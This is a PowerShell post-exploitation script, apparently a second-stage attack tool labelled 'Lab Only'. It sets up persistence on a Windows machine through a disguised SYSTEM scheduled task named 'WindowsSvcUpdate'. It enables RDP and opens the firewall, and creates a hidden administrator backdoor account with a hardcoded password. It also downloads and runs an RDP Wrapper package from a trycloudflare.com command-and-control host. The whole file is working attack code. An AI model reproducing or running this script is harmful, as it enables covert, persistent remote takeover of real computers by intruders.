<#
    stage2.ps1 - Lab Only
    - Creates Scheduled Task (T1053.005) -> runs persist.vbs every 30 min
    - Enables RDP + firewall rule
    - Creates hidden backdoor account
    - Deploys RDP Wrapper
#>

$C2Base = "https://routing-oriental-pairs-arena.trycloudflare.com"

# ---------- 1) Scheduled Task (T1053.005) ----------
$TaskName   = "WindowsSvcUpdate"
$VbsPath    = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\svc_upd.vbs"
$TaskAction = New-ScheduledTaskAction -Execute "wscript.exe" -Argument "`"$VbsPath`""
$TaskTrigger = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(5) `
               -RepetitionInterval (New-TimeSpan -Minutes 30)
Register-ScheduledTask -TaskName $TaskName -Action $TaskAction -Trigger $TaskTrigger `
                       -User "SYSTEM" -RunLevel Highest -Force | Out-Null

Write-Host "[+] Scheduled Task registered: $TaskName"

# ---------- 2) Enable RDP + Firewall ----------
Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' `
                 -Name 'fDenyTSConnections' -Value 0
Enable-NetFirewallRule -DisplayGroup "Remote Desktop"
Write-Host "[+] RDP enabled"

# ---------- 3) Hidden Backdoor Account ----------
$User = "svc_helpdesk"
$Pass = "P@ssw0rd!2025"
if (-not (Get-LocalUser -Name $User -ErrorAction SilentlyContinue)) {
    New-LocalUser -Name $User -Password (ConvertTo-SecureString $Pass -AsPlainText -Force) `
                  -FullName "Helpdesk Service" -Description " " -PasswordNeverExpires
    Add-LocalGroupMember -Group "Remote Desktop Users" -Member $User
    Add-LocalGroupMember -Group "Administrators"      -Member $User
    Write-Host "[+] Backdoor account created: $User"
}

# ---------- 4) RDP Wrapper (download + install) ----------
# ملاحظة: ممكن يستخدم نسخة معدلة أو build script
$RdpWrapperDir = "C:\Program Files\RDP Wrapper"
if (-not (Test-Path $RdpWrapperDir)) {
    $Zip = Join-Path $env:TEMP "rdpw.zip"
    try {
        (New-Object Net.WebClient).DownloadFile("$C2Base/rdpw.zip", $Zip)
        Expand-Archive -Path $Zip -DestinationPath $env:TEMP\rdpw -Force
        Start-Process -FilePath "$env:TEMP\rdpw\install.bat" -Verb RunAs -Wait
        Write-Host "[+] RDP Wrapper installed"
    } catch {
        Write-Host "[!] RDP Wrapper failed: $_"
    }
}